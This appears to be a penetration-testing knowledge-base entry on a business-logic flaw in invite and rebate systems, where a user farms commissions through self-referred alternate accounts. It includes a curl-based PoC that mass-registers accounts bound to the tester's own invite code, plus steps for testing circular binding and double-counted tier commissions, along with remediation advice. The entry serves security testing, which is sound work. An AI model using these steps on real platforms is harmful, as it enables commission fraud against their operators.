---
title: Invite Rebate Self-Referral Loop (Alt-Account Matrix Rebate Farming)
cve: None (business logic)
severity: high
cvss: 8.0
product: In-house agent/invite system
versions: Any
ports: 80, 443
keywords: invite, rebate, agent, self-referral, loop, commission
entry: /api/user/invite or inviteCode at registration
verified: false
sources: Compiled from public sources (business logic, no CVE)
---

## Fingerprint

```
POST /api/user/register   {"inviteCode":"XXXX"}
GET  /api/agent/team      → returns downline list and turnover
GET  /api/agent/commission
```

## Prerequisites

- One account; registration supports invite codes; rebates are settled as a percentage of turnover.

## PoC

```bash
# 1) Get your own invite code
curl -s https://target/api/user/invite -H "Authorization: Bearer <t>" | jq '.data.code'

# 2) Register alt accounts bound to yourself (try same IP/device first; if it passes, risk control is missing)
for i in 1 2 3; do
  curl -s -X POST https://target/api/user/register \
    -H 'Content-Type: application/json' \
    -d "{\"phone\":\"1390000000$i\",\"password\":\"Passw0rd!\",\"inviteCode\":\"<your code>\"}"
done

# 3) Alt accounts place bets to generate turnover → main account checks rebate
curl -s https://target/api/agent/commission -H "Authorization: Bearer <t>" | jq
# Verdict: rebate grows with alt-account turnover = hit
```

## Exploitation Steps

1. First confirm whether "self-referral" is possible (same IP, same device fingerprint);
2. Have alt accounts generate minimal turnover and check whether the rebate arrives (do not scale up at this step);
3. Test circular binding (A invites B, B invites A) and agent tiers (downlines inviting further downlines) to see whether commissions are double-counted;
4. Evidence: invite relationship graph + rebate transaction records.

## Remediation and Mitigation

- Registration risk control: restrict by same IP/device/payment method; prohibit self-referral (cross-validate inviter and invitee identities).
- Rebates should only be paid on "net losses," with a pre-withdrawal review added.

## References

- OWASP WSTG-BUSL-02; CWE-840.
